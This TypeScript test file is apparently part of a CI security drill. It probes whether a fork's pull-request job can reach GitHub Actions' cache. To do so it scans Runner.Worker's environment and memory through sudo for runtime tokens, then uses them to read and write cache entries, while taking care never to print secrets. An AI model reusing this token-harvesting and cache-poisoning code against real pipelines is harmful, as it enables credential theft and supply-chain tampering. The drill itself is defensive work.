// The cache probe of the fork drills (scripts/e2e/fork-drill/README.md says how a drill uses it).
// make-fork-head.sh copies it into a fork's head as packages/pi-shared/test/
// fork-drill-cache-probe.test.ts, where pi-shared's Bazel bun_test takes it and the shard job runs
// it in a fork's pull request run; with --lifecycle, it is packages/pi-shared/
// fork-drill-cache-probe.ts, which the root manifest's postinstall runs in Bazel's bun_install.
//
// It asks GitHub's cache service for the synthetic entry that .github/workflows/fork-drill.yaml's
// seed job saved, with up to MAX_TOKENS distinct runtime tokens it finds (in its own environment,
// and in the environment and the memory of Runner.Worker, through the runner's sudo where its
// own user may not read them), and for a save of an entry of its own. It reports omitted tokens.
// It prints one line per attempt:
// FORK-DRILL-PROBE and a JSON object (Attempt below). It prints no token, no Authorization
// header, no signed URL and no byte of the cached value: tokens have non-secret ordinals, and
// the value is named by whether it was there and whether its sha256 is the one the seed's
// control job wrote to its summary.
//
// The run ends in a failure in every case, since Bazel prints the log of a failed test alone
// (.bazelrc's --test_output=errors): either no-runner-visibility, where it cannot see the runner's
// Runner.Worker process and so proves no denial, or "probe finished: results above".
//
// It reads the seed's key, the value's sha256 and the cache path from FORK_DRILL_KEY,
// FORK_DRILL_VALUE_SHA256 and FORK_DRILL_PATH, else from fork-drill-cache-probe.json beside it
// (make-fork-head.sh --key, --value-sha256), since Bazel passes a test none of the job's
// environment. Without a key it asks for the seed's prefix.
import { test } from "bun:test";
import { createHash, randomBytes } from "node:crypto";
import { existsSync, readdirSync, readFileSync } from "node:fs";
import { createConnection } from "node:net";
import { userInfo } from "node:os";
import { basename, join } from "node:path";

const LINE = "FORK-DRILL-PROBE ";
// @actions/cache's v2 client: POST <ACTIONS_RESULTS_URL>twirp/<service>/<method>, JSON bodies with
// the proto field names, and the runtime token as a bearer token (internal/shared/cacheTwirpClient).
const SERVICE = "twirp/github.actions.results.api.v1.CacheService/";
const SEED_PREFIX = "fork-drill-synthetic-";
// fork-drill.yaml's path, ${{ runner.temp }}/fork-drill/synthetic-value, on a GitHub-hosted runner.
const SEED_PATH = "/home/runner/work/_temp/fork-drill/synthetic-value";
const RESULTS_URL = "https://results-receiver.actions.githubusercontent.com/";
const CONFIG = join(import.meta.dir, "fork-drill-cache-probe.json");
const JWT = /eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}/g;
const RESULTS = /https:\/\/[A-Za-z0-9.-]*results-receiver[A-Za-z0-9.-]*\//g;
// Bound sequential cache requests within the shard job's time limit; report every omission.
const MAX_TOKENS = 8;
const REQUEST_MS = 20_000;

type Attempt = {
  step: string;
  token_source?: string;
  token_ordinal?: number;
  http_status?: number | null;
  twirp_code?: string | null;
  entry_found?: boolean | null;
  value_present?: boolean | null;
  value_matches?: boolean | null;
  ok?: boolean | "unknown";
  signed_upload_url_present?: boolean;
  key?: string;
  version?: string;
  probe_sha256?: string;
  inputs_sha256?: string;
  expected_value_sha256?: string | null;
  save_value_sha256?: string;
  discovered?: number;
  selected?: number;
  omitted?: number;
  token_present?: boolean;
  results_url_present?: boolean;
  remote_cache_line?: boolean | null;
  grpc_listening?: boolean | null;
  http_listening?: boolean | null;
  detail?: string | null;
};

type Found = {
  tokens: Map<string, { token: string; sources: Set<string> }>;
  urls: Map<string, Set<string>>;
};

type Config = { key: string | null; valueSha256: string | null; path: string };

type Answer = {
  status: number | null;
  code: string | null;
  body: Record<string, unknown> | null;
  detail: string | null;
};

function record(fields: Attempt): void {
  console.log(LINE + JSON.stringify(fields));
}

function sha256(data: string | Uint8Array): string {
  return createHash("sha256").update(data).digest("hex");
}

function readConfig(): Config {
  const file: Record<string, unknown> = existsSync(CONFIG)
    ? JSON.parse(readFileSync(CONFIG, "utf8"))
    : {};
  const pick = (env: string | undefined, field: unknown): string | null =>
    env || (typeof field === "string" && field) || null;
  return {
    key: pick(process.env.FORK_DRILL_KEY, file.key),
    valueSha256:
      pick(process.env.FORK_DRILL_VALUE_SHA256, file.value_sha256)?.toLowerCase() ?? null,
    path: pick(process.env.FORK_DRILL_PATH, file.path) ?? SEED_PATH,
  };
}

// getCacheVersion of @actions/cache: the path list, the compression method (zstd-without-long
// where the runner has zstd, as GitHub's runners do) and the salt 1.0, joined by | and hashed.
function cacheVersion(path: string): string {
  return sha256([path, "zstd-without-long", "1.0"].join("|"));
}

// These bytes are synthetic, the same in D2 and D3; every create still uses a fresh nonce key.
const SAVE_BYTES = new TextEncoder().encode("fork-drill-probe\n");

function answers(port: number): Promise<boolean | null> {
  const { promise, resolve } = Promise.withResolvers<boolean | null>();
  const socket = createConnection({ host: "127.0.0.1", port });
  const finish = (answer: boolean | null) => {
    socket.destroy();
    resolve(answer);
  };
  socket.setTimeout(2_000, () => finish(null));
  socket.once("connect", () => finish(true));
  socket.once("error", (error: NodeJS.ErrnoException) =>
    finish(error.code === "ECONNREFUSED" ? false : null)
  );
  return promise;
}

async function remoteClient(): Promise<void> {
  let configured: boolean | null = null;
  try {
    // Bazel may replace HOME for a test; setup-bazel wrote the runner account's home file.
    const rc = readFileSync(join(userInfo().homedir, ".bazelrc"), "utf8");
    configured = /^(?!\s*#).*--remote_cache(?:=|\s)/m.test(rc);
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code === "ENOENT") configured = false;
  }
  const [grpc, http] = await Promise.all([answers(9092), answers(9093)]);
  record({
    step: "remote-client",
    remote_cache_line: configured,
    grpc_listening: grpc,
    http_listening: http,
    detail:
      configured === false && grpc === false && http === false
        ? "no endpoint configured or listening"
        : configured === true && grpc === true && http === true
          ? "endpoint configured and listening"
          : "endpoint configuration or listening unknown or partial",
  });
}

function runnerWorkers(): number[] {
  const pids: number[] = [];
  for (const name of readdirSync("/proc")) {
    if (!/^\d+$/.test(name) || Number(name) === process.pid) continue;
    let argv: string[];
    try {
      argv = readFileSync(`/proc/${name}/cmdline`, "latin1").split("\0");
    } catch {
      continue;
    }
    if (argv.some((arg) => /^Runner\.Worker(\.dll)?$/.test(basename(arg)))) pids.push(Number(name));
  }
  return pids;
}

// A JWT's claims, or null where its payload is no JSON object: such a string is no runtime token.
function claims(token: string): Record<string, unknown> | null {
  try {
    const payload = JSON.parse(Buffer.from(token.split(".")[1] ?? "", "base64url").toString());
    return typeof payload === "object" && payload !== null ? payload : null;
  } catch {
    return null;
  }
}

function take(found: Found, texts: Iterable<string>, source: string): [number, number] {
  let tokens = 0;
  let urls = 0;
  for (const text of texts) {
    for (const [token] of text.matchAll(JWT)) {
      if (claims(token) === null) continue;
      tokens++;
      const id = sha256(token);
      const entry = found.tokens.get(id) ?? { token, sources: new Set<string>() };
      entry.sources.add(source);
      found.tokens.set(id, entry);
    }
    for (const [url] of text.matchAll(RESULTS)) {
      urls++;
      found.urls.set(url, (found.urls.get(url) ?? new Set<string>()).add(source));
    }
  }
  return [tokens, urls];
}

// The stdout of argv run as this probe's user, else as root through the runner's passwordless
// sudo, and which of the two gave it.
function privileged(argv: string[]): { stdout: Buffer | null; via: string } {
  const tried: string[] = [];
  const forms: [string, string[]][] = [
    ["direct", argv],
    ["sudo", ["sudo", "-n", ...argv]],
  ];
  for (const [via, command] of forms) {
    try {
      const run = Bun.spawnSync(command, { stdout: "pipe", stderr: "ignore" });
      if (run.exitCode === 0) return { stdout: Buffer.from(run.stdout), via };
      tried.push(`${via} exit ${run.exitCode}`);
    } catch {
      tried.push(`${via} not runnable`);
    }
  }
  return { stdout: null, via: `refused (${tried.join(", ")})` };
}

// The memory scan, run by privileged() as `bun -e`: each readable anonymous region of the
// process, read through /proc/<pid>/mem in chunks that overlap by more than a token's length,
// searched as Latin-1 and as UTF-16LE at both alignments (.NET holds its strings as UTF-16). It
// writes what it found to its stdout, a pipe this probe reads and never prints.
function scanner(pid: number): string {
  return `
const fs = require("node:fs");
const JWT = ${JWT};
const RESULTS = ${RESULTS};
const CHUNK = 8 << 20;
const OVERLAP = 32 << 10;
const LIMIT = 4 * 1024 ** 3;
const tokens = new Set();
const urls = new Set();
let regions = 0;
let bytes = 0;
let unreadable = 0;
const fd = fs.openSync("/proc/${pid}/mem", "r");
for (const line of fs.readFileSync("/proc/${pid}/maps", "latin1").split("\\n")) {
  const m = /^([0-9a-f]+)-([0-9a-f]+) (\\S+) \\S+ \\S+ \\S+\\s*(.*)$/.exec(line);
  if (!m || m[3][0] !== "r") continue;
  if (m[4] && !/^\\[(heap|anon|stack)/.test(m[4])) continue;
  const end = parseInt(m[2], 16);
  regions++;
  let carry = Buffer.alloc(0);
  for (let at = parseInt(m[1], 16); at < end && bytes < LIMIT; at += CHUNK) {
    const chunk = Buffer.alloc(Math.min(CHUNK, end - at));
    let got;
    try {
      got = fs.readSync(fd, chunk, 0, chunk.length, at);
    } catch {
      unreadable++;
      break;
    }
    bytes += got;
    const view = Buffer.concat([carry, chunk.subarray(0, got)]);
    for (const text of [view.toString("latin1"), view.toString("utf16le"), view.subarray(1).toString("utf16le")]) {
      for (const [t] of text.matchAll(JWT)) if (tokens.size < 256) tokens.add(t);
      for (const [u] of text.matchAll(RESULTS)) urls.add(u);
    }
    carry = view.subarray(Math.max(0, view.length - OVERLAP));
  }
}
process.stdout.write(JSON.stringify({ tokens: [...tokens], urls: [...urls], regions, bytes, unreadable }));
`;
}

function scanMemory(found: Found, pid: number): void {
  const run = privileged([process.execPath, "-e", scanner(pid)]);
  let scan: {
    tokens: string[];
    urls: string[];
    regions: number;
    bytes: number;
    unreadable: number;
  };
  try {
    scan = JSON.parse(run.stdout?.toString() ?? "");
  } catch {
    record({ step: "discover", token_source: "runner-worker-memory", detail: run.via });
    return;
  }
  const [tokens, urls] = take(found, [...scan.tokens, ...scan.urls], "runner-worker-memory");
  record({
    step: "discover",
    token_source: "runner-worker-memory",
    detail: `via ${run.via}; regions=${scan.regions} bytes=${scan.bytes} unreadable=${scan.unreadable} jwt=${tokens} results_urls=${urls}`,
  });
}

function discover(found: Found, workers: number[]): void {
  const values = Object.values(process.env).filter((value): value is string => Boolean(value));
  const [envTokens, envUrls] = take(found, values, "step-env");
  record({
    step: "discover",
    token_source: "step-env",
    detail: `jwt=${envTokens} results_urls=${envUrls}`,
  });
  for (const pid of workers) {
    const environ = privileged(["cat", `/proc/${pid}/environ`]);
    const [tokens, urls] = environ.stdout
      ? take(found, [environ.stdout.toString("latin1")], "runner-worker-environ")
      : [0, 0];
    record({
      step: "discover",
      token_source: "runner-worker-environ",
      detail: `via ${environ.via}; jwt=${tokens} results_urls=${urls}`,
    });
    scanMemory(found, pid);
  }
}

// The error's name alone: a fetch error's message can hold the URL it asked, and a signed URL's
// query is its credential.
function failure(error: unknown): string {
  return `network error (${error instanceof Error ? error.name : typeof error})`;
}

async function twirp(base: string, method: string, token: string, body: object): Promise<Answer> {
  let response: Response;
  try {
    response = await fetch(new URL(SERVICE + method, base), {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
      body: JSON.stringify(body),
      signal: AbortSignal.timeout(REQUEST_MS),
    });
  } catch (error) {
    return { status: null, code: failure(error), body: null, detail: null };
  }
  let parsed: Record<string, unknown> | null = null;
  let detail: string | null = null;
  try {
    const body: unknown = JSON.parse(await response.text());
    if (typeof body === "object" && body !== null && !Array.isArray(body)) {
      parsed = body as Record<string, unknown>;
    } else {
      detail = "response body is not a JSON object";
    }
  } catch {
    // A parse error's message can quote the response, including a signed URL or a token.
    detail = "response body could not be parsed as JSON";
  }
  if (!response.ok) {
    const code = typeof parsed?.code === "string" ? parsed.code : null;
    return { status: response.status, code, body: null, detail };
  }
  return { status: response.status, code: null, body: parsed, detail };
}

// The file named like the seed's path in an actions/cache archive: a tar compressed with zstd
// (or gzip, where a runner has no zstd), each entry a 512-byte header and its data.
function entryOf(archive: Uint8Array<ArrayBuffer>, path: string): Uint8Array | null {
  let tar: Uint8Array;
  try {
    tar = Bun.zstdDecompressSync(archive);
  } catch {
    try {
      tar = Bun.gunzipSync(archive);
    } catch {
      return null;
    }
  }
  const text = (at: number, length: number) =>
    Buffer.from(tar.subarray(at, at + length))
      .toString("latin1")
      .split("\0", 1)[0] ?? "";
  let longName: string | null = null;
  let at = 0;
  while (at + 512 <= tar.length) {
    const name = text(at, 100);
    if (name === "") break;
    const size = Number.parseInt(text(at + 124, 12).trim() || "0", 8);
    const type = text(at + 156, 1);
    const data = tar.subarray(at + 512, at + 512 + size);
    const prefix = text(at + 345, 155);
    const full = longName ?? (prefix ? `${prefix}/${name}` : name);
    longName = null;
    if (type === "L") longName = text(at + 512, size);
    else if ((type === "0" || type === "") && basename(full) === basename(path)) return data;
    at += 512 + Math.ceil(size / 512) * 512;
  }
  return null;
}

async function download(url: string, who: Partial<Attempt>, config: Config): Promise<void> {
  try {
    const response = await fetch(url, { signal: AbortSignal.timeout(REQUEST_MS) });
    const archive = response.ok ? new Uint8Array(await response.arrayBuffer()) : null;
    const value = archive ? entryOf(archive, config.path) : null;
    const matches =
      value !== null && config.valueSha256 ? sha256(value) === config.valueSha256 : null;
    record({
      step: "download",
      ...who,
      http_status: response.status,
      entry_found: true,
      value_present: value !== null && value.length > 0,
      value_matches: matches,
    });
  } catch (error) {
    record({ step: "download", ...who, entry_found: true, detail: failure(error) });
  }
}

async function save(
  base: string,
  token: string,
  who: Partial<Attempt>,
  key: string,
  version: string
) {
  const create = await twirp(base, "CreateCacheEntry", token, { key, version });
  const upload = create.body?.signed_upload_url;
  const ok = typeof create.body?.ok === "boolean" ? create.body.ok : "unknown";
  const signed = typeof upload === "string" && upload !== "";
  const synthetic = { key, version, save_value_sha256: sha256(SAVE_BYTES) };
  record({
    step: "save-create",
    ...who,
    ...synthetic,
    http_status: create.status,
    twirp_code: create.code,
    ok,
    signed_upload_url_present: signed,
    detail: create.detail ?? (ok === "unknown" ? "no boolean ok field" : null),
  });
  if (ok !== true || !signed) return;
  try {
    const put = await fetch(upload, {
      method: "PUT",
      headers: { "x-ms-blob-type": "BlockBlob", "Content-Type": "application/octet-stream" },
      body: SAVE_BYTES,
      signal: AbortSignal.timeout(REQUEST_MS),
    });
    record({ step: "save-upload", ...who, ...synthetic, http_status: put.status });
    if (!put.ok) return;
  } catch (error) {
    record({ step: "save-upload", ...who, ...synthetic, detail: failure(error) });
    return;
  }
  const finalize = await twirp(base, "FinalizeCacheEntryUpload", token, {
    key,
    size_bytes: String(SAVE_BYTES.length),
    version,
  });
  const finalOk = typeof finalize.body?.ok === "boolean" ? finalize.body.ok : "unknown";
  record({
    step: "save-finalize",
    ...who,
    ...synthetic,
    http_status: finalize.status,
    twirp_code: finalize.code,
    ok: finalOk,
    detail: finalize.detail ?? (finalOk === "unknown" ? "no boolean ok field" : null),
  });
}

// The read actions/cache/restore makes for the seed: its key (else its prefix), the prefix as the
// one restore key, and the version of the seed's path.
async function readSeed(base: string, token: string, config: Config): Promise<Answer> {
  const read = await twirp(base, "GetCacheEntryDownloadURL", token, {
    key: config.key ?? SEED_PREFIX,
    restore_keys: [SEED_PREFIX],
    version: cacheVersion(config.path),
  });
  if (read.status === 200 && read.body !== null) {
    let detail: string | null = null;
    if (typeof read.body.ok !== "boolean") {
      detail = "cache read response has no boolean ok field";
    } else if (
      read.body.ok &&
      (typeof read.body.matched_key !== "string" ||
        read.body.matched_key === "" ||
        typeof read.body.signed_download_url !== "string" ||
        read.body.signed_download_url === "")
    ) {
      detail = "cache read response has no matched key or download URL";
    }
    if (detail !== null) return { ...read, body: null, detail };
  }
  return read;
}

async function tryToken(
  base: string,
  token: string,
  source: string,
  config: Config,
  nonce: string,
  ordinal: number
) {
  const who = { token_source: source, token_ordinal: ordinal };
  const read = await readSeed(base, token, config);
  const found = read.body?.ok === true;
  const matched = read.body?.matched_key;
  record({
    step: "read",
    ...who,
    http_status: read.status,
    twirp_code: read.code,
    entry_found: read.status === null || (read.status === 200 && read.body === null) ? null : found,
    detail: read.detail ?? (found ? `matched key ${matched}` : null),
  });
  const url = read.body?.signed_download_url;
  if (found && typeof url === "string" && url !== "") await download(url, who, config);
  await save(base, token, who, `fork-drill-probe-${nonce}-${ordinal}`, cacheVersion(config.path));
}

async function normalRestore(config: Config): Promise<void> {
  const token = process.env.ACTIONS_RUNTIME_TOKEN;
  const url = process.env.ACTIONS_RESULTS_URL;
  if (!token || !url) {
    const tokenState = token ? "set" : "absent";
    const urlState = url ? "set" : "absent";
    record({
      step: "normal-restore",
      token_source: "step-env",
      token_present: Boolean(token),
      results_url_present: Boolean(url),
      detail: `absent: ACTIONS_RUNTIME_TOKEN ${tokenState}, ACTIONS_RESULTS_URL ${urlState}`,
    });
    return;
  }
  const read = await readSeed(url, token, config);
  record({
    step: "normal-restore",
    token_source: "step-env",
    token_present: true,
    results_url_present: true,
    http_status: read.status,
    twirp_code: read.code,
    entry_found:
      read.status === null || (read.status === 200 && read.body === null)
        ? null
        : read.body?.ok === true,
    detail: read.detail,
  });
}

test("fork drill cache probe", async () => {
  await remoteClient();
  const workers = runnerWorkers();
  if (workers.length === 0) {
    record({ step: "runner-visibility", detail: "no-runner-visibility" });
    throw new Error(
      "no-runner-visibility: no process of /proc is Runner.Worker, so this run proves no denial; run the probe from the lifecycle script instead (make-fork-head.sh --lifecycle)"
    );
  }
  record({ step: "runner-visibility", detail: `Runner.Worker pids ${workers.join(",")}` });
  const config = readConfig();
  record({
    step: "probe-config",
    key: config.key ?? SEED_PREFIX,
    version: cacheVersion(config.path),
    expected_value_sha256: config.valueSha256,
    probe_sha256: sha256(readFileSync(import.meta.path)),
    inputs_sha256: sha256(JSON.stringify({ path: config.path, restore_keys: [SEED_PREFIX] })),
    save_value_sha256: sha256(SAVE_BYTES),
  });
  await normalRestore(config);

  const found: Found = { tokens: new Map(), urls: new Map() };
  discover(found, workers);
  let url = RESULTS_URL;
  let urlSource = "the public default";
  const firstUrl = [...found.urls][0];
  if (process.env.ACTIONS_RESULTS_URL) {
    url = process.env.ACTIONS_RESULTS_URL;
    urlSource = "step-env";
  } else if (firstUrl) {
    url = firstUrl[0];
    urlSource = [...firstUrl[1]].join("+");
  }
  // A token whose claims name an Actions scope (the runtime token's `scp`) is asked first.
  const scoped = (token: string) => String(claims(token)?.scp ?? "").includes("Actions.");
  const tokens = [...found.tokens.values()].sort(
    (a, b) => Number(scoped(b.token)) - Number(scoped(a.token))
  );
  const asked = tokens.slice(0, MAX_TOKENS);
  const omitted = tokens.length - asked.length;
  record({
    step: "discover-summary",
    discovered: tokens.length,
    selected: asked.length,
    omitted,
    detail: `discovered=${tokens.length}, selected=${asked.length}, omitted=${omitted}, limit=${MAX_TOKENS}; completeness=${omitted === 0 ? "all discovered tokens selected" : "INCOMPLETE EVIDENCE"}; results URL from ${urlSource}`,
  });
  const nonce = randomBytes(8).toString("hex");
  for (const [index, { token, sources }] of asked.entries()) {
    await tryToken(url, token, [...sources].join("+"), config, nonce, index + 1);
  }
  throw new Error("probe finished: results above");
}, 300_000);
